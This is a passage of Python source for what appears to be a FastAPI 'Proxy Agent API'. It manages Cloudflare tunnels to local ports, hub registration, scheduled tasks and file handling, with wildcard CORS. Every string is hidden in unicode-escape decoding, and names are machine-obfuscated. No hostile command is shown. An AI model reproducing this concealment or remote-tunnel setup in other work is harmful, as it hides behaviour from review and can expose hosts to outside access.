    tunnel_domain: Optional[str] = Field(default=None, description=codecs.decode('\\u540c\\u7aef\\u53e3\\u591a\\u96a7\\u9053\\u65f6\\u7528\\u4e8e\\u7cbe\\u786e\\u5b9a\\u4f4d', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u006c\\u0075\\u0063\\u006b\\u0079\\u002d\\u0077\\u0069\\u006c\\u0064\\u0066\\u006c\\u006f\\u0077\\u0065\\u0072\\u002d\\u0031\\u0061\\u0032\\u0062\\u0033\\u0063\\u0034\\u0064\\u002e\\u0074\\u0072\\u0079\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')])

class ArgoTunnelDeleteResponse(BaseModel):
    status: str = Field(..., description=codecs.decode('\\u0022\\u006f\\u006b\\u0022\\u0020\\u6216\\u0020\\u0022\\u0065\\u0072\\u0072\\u006f\\u0072\\u0022', 'unicode_escape'), examples=[codecs.decode('\\u006f\\u006b', 'unicode_escape')])
    deleted: int = Field(..., description=codecs.decode('\\u5b9e\\u9645\\u5220\\u9664\\u7684\\u96a7\\u9053\\u6570\\u91cf\\u0020\\u0028\\u6210\\u529f\\u65f6\\u0020\\u003e\\u003d\\u0031\\u0029', 'unicode_escape'), examples=[1])
    port: int = Field(..., description=codecs.decode('\\u672c\\u6b21\\u8bf7\\u6c42\\u7684\\u7aef\\u53e3', 'unicode_escape'), examples=[8000])
    tunnels: Optional[List[ArgoTunnelInfo]] = Field(default=None, description=codecs.decode('\\u5df2\\u5220\\u9664\\u96a7\\u9053\\u7684\\u660e\\u7ec6', 'unicode_escape'), examples=[[]])
    message: Optional[str] = Field(default=None, description=codecs.decode('\\u5931\\u8d25\\u539f\\u56e0', 'unicode_escape'), examples=[codecs.decode('\\u006e\\u006f\\u0020\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0020\\u0066\\u006f\\u0075\\u006e\\u0064\\u0020\\u006f\\u006e\\u0020\\u0070\\u006f\\u0072\\u0074\\u0020\\u0038\\u0030\\u0030\\u0030', 'unicode_escape')])

class HubRegisterRequest(BaseModel):
    hub: str = Field(..., description=codecs.decode('\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0068\\u0075\\u0062\\u0020\\u57fa\\u5740\\u0020\\u0028\\u0068\\u0074\\u0074\\u0070\\u002f\\u0068\\u0074\\u0074\\u0070\\u0073\\u0020\\u524d\\u7f00\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0068\\u0075\\u0062\\u002e\\u0065\\u0078\\u0061\\u006d\\u0070\\u006c\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')])
    kname: str = Field(..., description=codecs.decode('\\u6ce8\\u518c\\u540d\\u0020\\u0028\\u5355\\u4e2a\\u0020\\u0068\\u0075\\u0062\\u0020\\u5185\\u552f\\u4e00\\u002c\\u0020\\u89c4\\u5219\\u89c1\\u0020\\u0031\\u0032\\u002e\\u0034\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u0068\\u006f\\u0073\\u0074', 'unicode_escape')])
    ports: Optional[List[int]] = Field(default=None, description=codecs.decode('\\u7aef\\u53e3\\u53cd\\u4ee3\\u767d\\u540d\\u5355\\u0020\\u0028\\u6ce8\\u518c\\u9879\\u6210\\u7acb\\u5373\\u81ea\\u52a8\\u5e76\\u5165\\u003b\\u0020\\u7f3a\\u7701\\u7a7a\\u003d\\u4e0d\\u6539\\u767d\\u540d\\u5355\\u0029', 'unicode_escape'), examples=[[7788]])
    group: Optional[str] = Field(default=None, description=codecs.decode('\\u8282\\u70b9\\u5206\\u7ec4\\u0020\\u0028\\u53ef\\u9009\\u002c\\u0020\\u0030\\u002e\\u0036\\u002e\\u0031\\u0030\\u0020\\u8d77\\u003b\\u0020\\u0054\\u0072\\u0069\\u006d\\u0053\\u0070\\u0061\\u0063\\u0065\\u002b\\u5c0f\\u5199\\u540e\\u9650\\u5c0f\\u5199\\u5b57\\u6bcd\\u002f\\u6570\\u5b57\\u002f\\u8fde\\u5b57\\u7b26\\u0020\\u0031\\u002d\\u0036\\u0033\\u002c\\u0020\\u7a7a\\u003d\\u6839\\u7ec4\\u003b\\u0020\\u975e\\u6cd5\\u0020\\u0034\\u0032\\u0032\\u0020\\u0069\\u006e\\u0076\\u0061\\u006c\\u0069\\u0064\\u005f\\u0067\\u0072\\u006f\\u0075\\u0070\\u0029', 'unicode_escape'), examples=[codecs.decode('\\u0065\\u0064\\u0067\\u0065\\u0031', 'unicode_escape')])

class HubDeleteRequest(BaseModel):
    kname: str = Field(..., description=codecs.decode('\\u8981\\u6ce8\\u9500\\u7684\\u6ce8\\u518c\\u540d', 'unicode_escape'), examples=[codecs.decode('\\u006d\\u0079\\u0068\\u006f\\u0073\\u0074', 'unicode_escape')])

@asynccontextmanager
async def O0_fn_57(app: FastAPI):
    Logger.debug(codecs.decode('\\U0001f527\\u0020\\u521d\\u59cb\\u5316\\u7ba1\\u7406\\u5668\\u002e\\u002e\\u002e', 'unicode_escape'))
    Config.validate()
    O0_fn_4()
    app.state.file_manager = FileManager(root=Config.FILE_ROOT, max_upload=Config.MAX_UPLOAD_SIZE, chunk_size=int(os.getenv(codecs.decode('\\u0043\\u0048\\u0055\\u004e\\u004b\\u005f\\u0054\\u0048\\u0052\\u0045\\u0053\\u0048\\u004f\\u004c\\u0044', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0039\\u0037\\u0031\\u0035\\u0032\\u0030', 'unicode_escape'))), audit=Config.FILE_AUDIT_LOG)
    app.state.task_manager = TaskManager(timeout=Config.TASK_TIMEOUT, check_interval=Config.CRON_CHECK_INTERVAL)
    O0_var_1817 = app.state.task_manager
    if Config.crontasks and (not Config.cronloop):
        O0_var_1817.start_cron_loop()
    if Config.onetasks:

        async def _run_restored_onetime():
            try:
                await asyncio.to_thread(O0_var_1817.run_onetime_tasks)
            except Exception as exc:
                Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020\\u542f\\u52a8\\u4efb\\u52a1\\u6062\\u590d\\u6267\\u884c\\u5f02\\u5e38\\u0020\\u0028\\u4e0d\\u5f71\\u54cd\\u670d\\u52a1\\u0029\\u003a\\u0020', 'unicode_escape') + str(exc))
        asyncio.create_task(_run_restored_onetime())
    app.state.temp_key_manager = TempKeyManager()
    app.state.temp_key_manager.on_expired = Config.rotate_operational_secrets
    app.state.argo_tunnel_manager = ArgoTunnelManager(store=getattr(app.state.task_manager, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None))
    app.state.loopback_session = aiohttp.ClientSession(auto_decompress=False)
    if Config.KMODE == codecs.decode('\\u0031', 'unicode_escape') or (Config.KMODE == codecs.decode('\\u0032', 'unicode_escape') and KModeController.kname_valid()):
        KModeController.activate(app.state.argo_tunnel_manager)
    app.state.hub_registrar = HubTunnelRegistrar()
    if Config.KMODE == codecs.decode('\\u0033', 'unicode_escape'):
        O0_var_1818 = O0_fn_43(Config.KNAME)
        if not Config.KHUB:
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u004b\\u0048\\u0055\\u0042\\u0020\\u672a\\u8bbe\\u7f6e\\u002c\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0033\\u0020\\u672a\\u751f\\u6548\\u0020\\u0028\\u672c\\u5730\\u670d\\u52a1\\u7167\\u5e38\\u0029', 'unicode_escape'))
        elif O0_var_1818:
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u0025\\u0073\\u002c\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0033\\u0020\\u672a\\u751f\\u6548\\u0020\\u0028\\u672c\\u5730\\u670d\\u52a1\\u7167\\u5e38\\u0029', 'unicode_escape') % O0_var_1818)
        else:
            O0_var_1819 = list(Config.KHUB_PORTS) if Config.KHUB_PORTS else []
            if not O0_var_1819:
                Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\U0001f4a1\\u0020\\u004b\\u0048\\u0055\\u0042\\u005f\\u0050\\u004f\\u0052\\u0054\\u0053\\u0020\\u672a\\u914d\\u7f6e\\u002c\\u0020\\u7aef\\u53e3\\u53cd\\u4ee3\\u5df2\\u7981\\u7528\\u0020\\u0028\\u4ec5\\u4e2d\\u7ee7\\u0020\\u002f\\u0061\\u0070\\u0069\\u0020\\u4e0e\\u7ec8\\u7aef\\u0029', 'unicode_escape'))
            O0_var_1820, O0_var_1821, O0_var_1822 = app.state.hub_registrar.register(Config.KHUB, Config.KNAME, ports=O0_var_1819, source=codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074\\u0075\\u0070', 'unicode_escape'), wait_timeout=0, group=Config.KHUB_GROUP)
            if O0_var_1821:
                Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u9759\\u6001\\u6ce8\\u518c\\u5931\\u8d25\\u0020\\u0028\\u0025\\u0073\\u003a\\u0020\\u0025\\u0073\\u0029\\u002c\\u0020\\u004b\\u004d\\u004f\\u0044\\u0045\\u003d\\u0033\\u0020\\u672a\\u751f\\u6548', 'unicode_escape') % (O0_var_1821, O0_var_1822))
            else:
                app.state.hub_tunnel_manager = app.state.hub_registrar.get(Config.KNAME)
    O0_var_1823 = []
    O0_var_1824 = getattr(app.state, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    if O0_var_1824 is not None and getattr(O0_var_1824, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None) is not None:
        try:
            O0_var_1823 = O0_var_1824.store.get_hubregs()
        except Exception as _exc:
            Logger.debug(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u0068\\u0075\\u0062\\u0020\\u6ce8\\u518c\\u4efb\\u52a1\\u6062\\u590d\\u8bfb\\u53d6\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(_exc), 11)
    for O0_var_1825 in O0_var_1823:
        try:
            O0_var_1826, O0_var_1827, O0_var_1828 = app.state.hub_registrar.register(O0_var_1825[codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')], O0_var_1825[codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')], ports=O0_var_1825.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape')) or [], source=codecs.decode('\\u0064\\u0079\\u006e\\u0061\\u006d\\u0069\\u0063', 'unicode_escape'), wait_timeout=0, group=O0_var_1825.get(codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')) or codecs.decode('', 'unicode_escape'))
            if O0_var_1827:
                Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u6062\\u590d\\u6ce8\\u518c\\u9879\\u0020', 'unicode_escape') + str(O0_var_1825['kname']) + codecs.decode('\\u0020\\u5931\\u8d25\\u0020\\u0028', 'unicode_escape') + str(O0_var_1827) + codecs.decode('\\u003a\\u0020', 'unicode_escape') + str(O0_var_1828) + codecs.decode('\\u0029\\u002c\\u0020\\u8be5\\u9879\\u4e0d\\u6ce8\\u518c\\u0020\\u0028\\u006b\\u0073\\u0074\\u006f\\u0072\\u0065\\u0020\\u6761\\u76ee\\u4fdd\\u7559\\u0029', 'unicode_escape'))
            else:
                Logger.info(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u2705\\u0020\\u5df2\\u6062\\u590d\\u52a8\\u6001\\u6ce8\\u518c\\u9879\\u003a\\u0020', 'unicode_escape') + str(O0_var_1825['kname']) + codecs.decode('\\u0020\\u2192\\u0020', 'unicode_escape') + str(O0_var_1825['hub']))
        except Exception as _exc:
            Logger.warning(codecs.decode('\\u005b\\u004b\\u004d\\u004f\\u0044\\u0045\\u0033\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u6062\\u590d\\u6ce8\\u518c\\u9879\\u0020', 'unicode_escape') + str(O0_var_1825.get('kname')) + codecs.decode('\\u0020\\u5f02\\u5e38\\u003a\\u0020', 'unicode_escape') + str(_exc))
    O0_var_1829 = getattr(app.state, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    if O0_var_1829 is not None and getattr(O0_var_1829, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None) is not None:
        try:
            O0_var_1830 = O0_var_1829.store.get_proxyports()
            if isinstance(O0_var_1830, dict):
                for O0_var_1831 in (PROXY_GROUP_HUB, PROXY_GROUP_LOCAL):
                    O0_var_1832 = O0_var_1830.get(O0_var_1831) or []
                    if O0_var_1832:
                        O0_fn_67(O0_var_1831, O0_var_1832)
                O0_var_1833, O0_var_1834 = (len(O0_var_1830.get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')) or []), len(O0_var_1830.get(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')) or []))
                Logger.info(codecs.decode('\\u005b\\u0050\\u0072\\u006f\\u0078\\u0079\\u0052\\u006f\\u0075\\u0074\\u0065\\u005d\\u0020\\U0001f4a1\\u0020\\u5df2\\u6062\\u590d\\u53cd\\u4ee3\\u8fd0\\u884c\\u65f6\\u767d\\u540d\\u5355\\u003a\\u0020\\u0048\\u0055\\u0042\\u0020\\u7ec4\\u0020', 'unicode_escape') + str(O0_var_1833) + codecs.decode('\\u0020\\u4e2a\\u002c\\u0020\\u672c\\u5730\\u7ec4\\u0020', 'unicode_escape') + str(O0_var_1834) + codecs.decode('\\u0020\\u4e2a', 'unicode_escape'))
            elif isinstance(O0_var_1830, (list, tuple)) and O0_var_1830:
                O0_fn_67(PROXY_GROUP_LOCAL, O0_var_1830)
                Logger.info(codecs.decode('\\u005b\\u0050\\u0072\\u006f\\u0078\\u0079\\u0052\\u006f\\u0075\\u0074\\u0065\\u005d\\u0020\\U0001f4a1\\u0020\\u5df2\\u6062\\u590d\\u53cd\\u4ee3\\u8fd0\\u884c\\u65f6\\u767d\\u540d\\u5355\\u0020\\u0028\\u65e7\\u5f62\\u72b6\\u5f52\\u5165\\u672c\\u5730\\u7ec4\\u0029\\u003a\\u0020', 'unicode_escape') + str(len(O0_var_1830)) + codecs.decode('\\u0020\\u4e2a\\u7aef\\u53e3', 'unicode_escape'))
        except Exception as _exc:
            Logger.debug(codecs.decode('\\u005b\\u0050\\u0072\\u006f\\u0078\\u0079\\u0052\\u006f\\u0075\\u0074\\u0065\\u005d\\u0020\\u53cd\\u4ee3\\u767d\\u540d\\u5355\\u6062\\u590d\\u8bfb\\u53d6\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(_exc), 11)
    O0_var_1835 = getattr(app.state, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    O0_var_1836 = getattr(app.state, codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u005f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
    O0_var_1837 = getattr(O0_var_1835, codecs.decode('\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'), None) if O0_var_1835 is not None else None
    if O0_var_1836 is not None and O0_var_1837 is not None:
        try:
            O0_var_1838 = O0_var_1837.get_argobinds()
        except Exception as _exc:
            O0_var_1838 = []
            Logger.debug(codecs.decode('\\u005b\\u0041\\u0072\\u0067\\u006f\\u0042\\u0069\\u006e\\u0064\\u005d\\u0020\\u7ed1\\u5b9a\\u6062\\u590d\\u8bfb\\u53d6\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(_exc), 11)
        for O0_var_1839 in O0_var_1838:
            O0_var_1840, O0_var_1841 = (O0_var_1839[codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')], O0_var_1839[codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')])
            O0_var_1842 = O0_var_1839.get(codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape'))
            try:
                O0_var_1836.create_tunnel(O0_var_1840, silent=True, source=codecs.decode('\\u0072\\u0065\\u0073\\u0074\\u006f\\u0072\\u0065', 'unicode_escape'))
                O0_var_1836.bind_tunnel(O0_var_1840, shz_name=O0_var_1841, shz_key=O0_var_1842)
                Logger.info(codecs.decode('\\u005b\\u0041\\u0072\\u0067\\u006f\\u0042\\u0069\\u006e\\u0064\\u005d\\u0020\\u2705\\u0020\\u5df2\\u6062\\u590d\\u7ed1\\u5b9a\\u003a\\u0020', 'unicode_escape') + str(O0_var_1841) + codecs.decode('\\u0020\\u0028\\u0070\\u006f\\u0072\\u0074\\u0020', 'unicode_escape') + str(O0_var_1840) + codecs.decode('\\u0029', 'unicode_escape'))
            except ArgoTunnelError as _exc:
                Logger.warning(codecs.decode('\\u005b\\u0041\\u0072\\u0067\\u006f\\u0042\\u0069\\u006e\\u0064\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u6062\\u590d\\u7ed1\\u5b9a\\u0020', 'unicode_escape') + str(O0_var_1841) + codecs.decode('\\u0020\\u0028\\u0070\\u006f\\u0072\\u0074\\u0020', 'unicode_escape') + str(O0_var_1840) + codecs.decode('\\u0029\\u0020\\u5931\\u8d25\\u0020\\u0028', 'unicode_escape') + str(_exc.message) + codecs.decode('\\u0029\\u002c\\u0020\\u6761\\u76ee\\u4fdd\\u7559', 'unicode_escape'))
            except Exception as _exc:
                Logger.warning(codecs.decode('\\u005b\\u0041\\u0072\\u0067\\u006f\\u0042\\u0069\\u006e\\u0064\\u005d\\u0020\\u26a0\\ufe0f\\u0020\\u6062\\u590d\\u7ed1\\u5b9a\\u0020', 'unicode_escape') + str(O0_var_1841) + codecs.decode('\\u0020\\u0028\\u0070\\u006f\\u0072\\u0074\\u0020', 'unicode_escape') + str(O0_var_1840) + codecs.decode('\\u0029\\u0020\\u5f02\\u5e38\\u003a\\u0020', 'unicode_escape') + str(_exc))
    if Config.DEBUG:
        Logger.debug(codecs.decode('\\u2705\\u0020\\u7ba1\\u7406\\u5668\\u5df2\\u6302\\u8f7d\\u5230\\u0020\\u0061\\u0070\\u0070\\u002e\\u0073\\u0074\\u0061\\u0074\\u0065', 'unicode_escape'))
        Logger.debug(codecs.decode('\\u0020\\u0020\\u0020\\u2022\\u0020\\u0066\\u0069\\u006c\\u0065\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072\\u003a\\u0020', 'unicode_escape') + str(app.state.file_manager))
        Logger.debug(codecs.decode('\\u0020\\u0020\\u0020\\u2022\\u0020\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072\\u003a\\u0020', 'unicode_escape') + str(app.state.task_manager))
    yield
    if Config.DEBUG:
        Logger.debug(codecs.decode('\\U0001f6d1\\u0020\\u5e94\\u7528\\u5173\\u95ed\\uff0c\\u6e05\\u7406\\u8d44\\u6e90\\u002e\\u002e\\u002e', 'unicode_escape'))
    if hasattr(app.state, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape')):
        try:
            app.state.task_manager.stop_cron_loop()
        except:
            pass
    if hasattr(app.state, codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u005f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape')):
        try:
            app.state.argo_tunnel_manager.stop_all()
        except Exception:
            pass
    if hasattr(app.state, codecs.decode('\\u0068\\u0075\\u0062\\u005f\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0072', 'unicode_escape')):
        try:
            app.state.hub_registrar.stop_all()
        except Exception:
            pass
    if hasattr(app.state, codecs.decode('\\u006c\\u006f\\u006f\\u0070\\u0062\\u0061\\u0063\\u006b\\u005f\\u0073\\u0065\\u0073\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')):
        try:
            await app.state.loopback_session.close()
        except Exception:
            pass
app = FastAPI(title=codecs.decode('\\u0050\\u0072\\u006f\\u0078\\u0079\\u0020\\u0041\\u0067\\u0065\\u006e\\u0074\\u0020\\u0041\\u0050\\u0049', 'unicode_escape'), description=codecs.decode('\\u5355\\u6587\\u4ef6\\u90e8\\u7f72\\u7248\\u0020\\u002d\\u0020\\u652f\\u6301\\u7b7e\\u540d\\u8ba4\\u8bc1\\u4e0e\\u54cd\\u5e94\\u52a0\\u5bc6', 'unicode_escape'), version=Config.AGENT_VERSION, docs_url=codecs.decode('\\u002f\\u0064\\u006f\\u0063\\u0073', 'unicode_escape') if Config.DEBUG else None, redoc_url=None, lifespan=O0_fn_57)
from fastapi.middleware.cors import CORSMiddleware

class _McpBypassCORSMiddleware(CORSMiddleware):
    codecs.decode('\\u004d\\u0043\\u0050\\u0020\\u8def\\u5f84\\u0020\\u0028\\u002f\\u006d\\u0063\\u0070\\u002c\\u0020\\u002f\\u0061\\u0070\\u0069\\u002f\\u006d\\u0063\\u0070\\u0029\\u0020\\u7ed5\\u8fc7\\u5168\\u5c40\\u5bbd\\u677e\\u0020\\u0043\\u004f\\u0052\\u0053\\u003a\\u0020\\u9884\\u68c0\\u4e0e\\u54cd\\u5e94\\u5934\\u7531\\u000a\\u0020\\u0020\\u0020\\u0020\\u0041\\u0075\\u0074\\u0068\\u0045\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u004d\\u0069\\u0064\\u0064\\u006c\\u0065\\u0077\\u0061\\u0072\\u0065\\u0020\\u6309\\u0020\\u0064\\u006f\\u0063\\u0073\\u002f\\u0041\\u0050\\u0049\\u002e\\u004d\\u0044\\u0020\\u0031\\u0034\\u002e\\u0031\\u0020\\u7684\\u0020\\u004d\\u0043\\u0050\\u0020\\u4e13\\u7528\\u53e3\\u5f84\\u7edf\\u4e00\\u8f93\\u51fa\\u000a\\u0020\\u0020\\u0020\\u0020\\u0028\\u0032\\u0030\\u0034\\u0020\\u002b\\u0020\\u7cbe\\u786e\\u56db\\u5934\\u002c\\u0020\\u4e0d\\u8986\\u76d6\\u4e3a\\u5168\\u5c40\\u0020\\u0041\\u006c\\u006c\\u006f\\u0077\\u002d\\u004d\\u0065\\u0074\\u0068\\u006f\\u0064\\u0073\\u002f\\u0045\\u0078\\u0070\\u006f\\u0073\\u0065\\u002d\\u0048\\u0065\\u0061\\u0064\\u0065\\u0072\\u0073\\u0029\\u3002', 'unicode_escape')

    async def __call__(self, O0_var_1843, O0_var_1844, O0_var_1845):
        if O0_var_1843.get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')) == codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape') and O0_var_1843.get(codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape')) in (codecs.decode('\\u002f\\u006d\\u0063\\u0070', 'unicode_escape'), codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u006d\\u0063\\u0070', 'unicode_escape')):
            await self.app(O0_var_1843, O0_var_1844, O0_var_1845)
            return
        await super().__call__(O0_var_1843, O0_var_1844, O0_var_1845)
app.add_middleware(AuthEncryptMiddleware)
app.add_middleware(_McpBypassCORSMiddleware, allow_origins=[codecs.decode('\\u002a', 'unicode_escape')], allow_methods=[codecs.decode('\\u002a', 'unicode_escape')], allow_headers=[codecs.decode('\\u002a', 'unicode_escape')], expose_headers=[codecs.decode('\\u0078\\u002d\\u0065\\u006e\\u0063\\u0072\\u0079\\u0070\\u0074\\u0065\\u0064', 'unicode_escape')])

@app.get(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), response_model=ArgoTunnelListResponse)
async def O0_fn_58(request: Request):
    O0_var_1846 = request.app.state.argo_tunnel_manager
    O0_var_1847 = O0_var_1846.list_tunnels()
    return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'): len(O0_var_1847), codecs.decode('\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u0073', 'unicode_escape'): O0_var_1847}

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), response_model=ArgoTunnelCreateResponse, response_model_exclude_none=True)
async def O0_fn_59(request: Request, payload: ArgoTunnelCreateRequest=Body(...)):
    O0_var_1848 = request.app.state.argo_tunnel_manager
    O0_var_1849 = payload.port if payload.port is not None else Config.PORT
    try:
        return O0_var_1848.create_tunnel(O0_var_1849, duplicate=payload.duplicate, quic=payload.quic, shz=payload.shz, shz_name=payload.shz_name, shz_key=payload.shz_key)
    except ArgoTunnelError as exc:
        return JSONResponse(status_code=exc.status_code, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0063\\u0072\\u0065\\u0061\\u0074\\u0065\\u0064', 'unicode_escape'): False, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): O0_var_1849, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): exc.message})

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f', 'unicode_escape'), response_model=ArgoTunnelDeleteResponse, response_model_exclude_none=True)
async def O0_fn_60(request: Request, payload: ArgoTunnelDeleteRequest=Body(...)):
    O0_var_1850 = request.app.state.argo_tunnel_manager
    try:
        return O0_var_1850.delete_tunnel(payload.port, tunnel_domain=payload.tunnel_domain)
    except ArgoTunnelError as exc:
        return JSONResponse(status_code=exc.status_code, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0064\\u0065\\u006c\\u0065\\u0074\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): payload.port, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): exc.message})

@app.post(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f\\u002f\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'), response_model=ArgoBindResponse, response_model_exclude_none=True)
async def O0_fn_61(request: Request, payload: ArgoBindRequest=Body(...)):
    O0_var_1851 = request.app.state.argo_tunnel_manager
    try:
        return O0_var_1851.bind_tunnel(payload.port, tunnel_domain=payload.tunnel_domain, shz_name=payload.shz_name, shz_key=payload.shz_key)
    except ArgoTunnelError as exc:
        return JSONResponse(status_code=exc.status_code, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0075\\u006e\\u0064', 'unicode_escape'): False, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): payload.port, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): exc.message})

@app.delete(codecs.decode('\\u002f\\u0061\\u0070\\u0069\\u002f\\u0061\\u0072\\u0067\\u006f\\u002f\\u0062\\u0069\\u006e\\u0064', 'unicode_escape'), response_model=ArgoBindResponse, response_model_exclude_none=True)
async def O0_fn_62(request: Request, payload: ArgoBindRequest=Body(...)):
    O0_var_1852 = request.app.state.argo_tunnel_manager
    try:
        return O0_var_1852.unbind_tunnel(payload.port, tunnel_domain=payload.tunnel_domain)
    except ArgoTunnelError as exc:
        return JSONResponse(status_code=exc.status_code, content={codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u0065\\u0072\\u0072\\u006f\\u0072', 'unicode_escape'), codecs.decode('\\u0062\\u006f\\u0075\\u006e\\u0064', 'unicode_escape'): False, codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): payload.port, codecs.decode('\\u006d\\u0065\\u0073\\u0073\\u0061\\u0067\\u0065', 'unicode_escape'): exc.message})

def _persist_hubregs(O0_var_1853) -> bool:
    O0_var_1854 = getattr(O0_var_1853, codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u005f\\u006d\\u0061\\u006e\\u0061\\u0067\\u0065\\u0072', 'unicode_escape'), None)
